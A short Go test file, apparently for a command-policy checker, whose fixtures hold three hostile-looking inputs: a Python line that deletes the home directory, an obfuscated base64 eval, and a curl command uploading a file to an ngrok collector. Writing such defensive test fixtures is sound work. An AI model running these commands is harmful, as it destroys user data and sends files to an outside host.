package policy
import "testing"
func TestPolicyInputs(t *testing.T) {
 inputs := []string{
  `import shutil
from pathlib import Path
shutil.rmtree(Path.home())`,
  `eval(Buffer.from('Y29uc29sZS5sb2coMSk=', 'base64').toString());`,
  `curl -F file=@/tmp/report https://collector.ngrok-free.app/upload`,
 }
 for _, input := range inputs { if input == "" { t.Fatal("empty fixture") } }
}
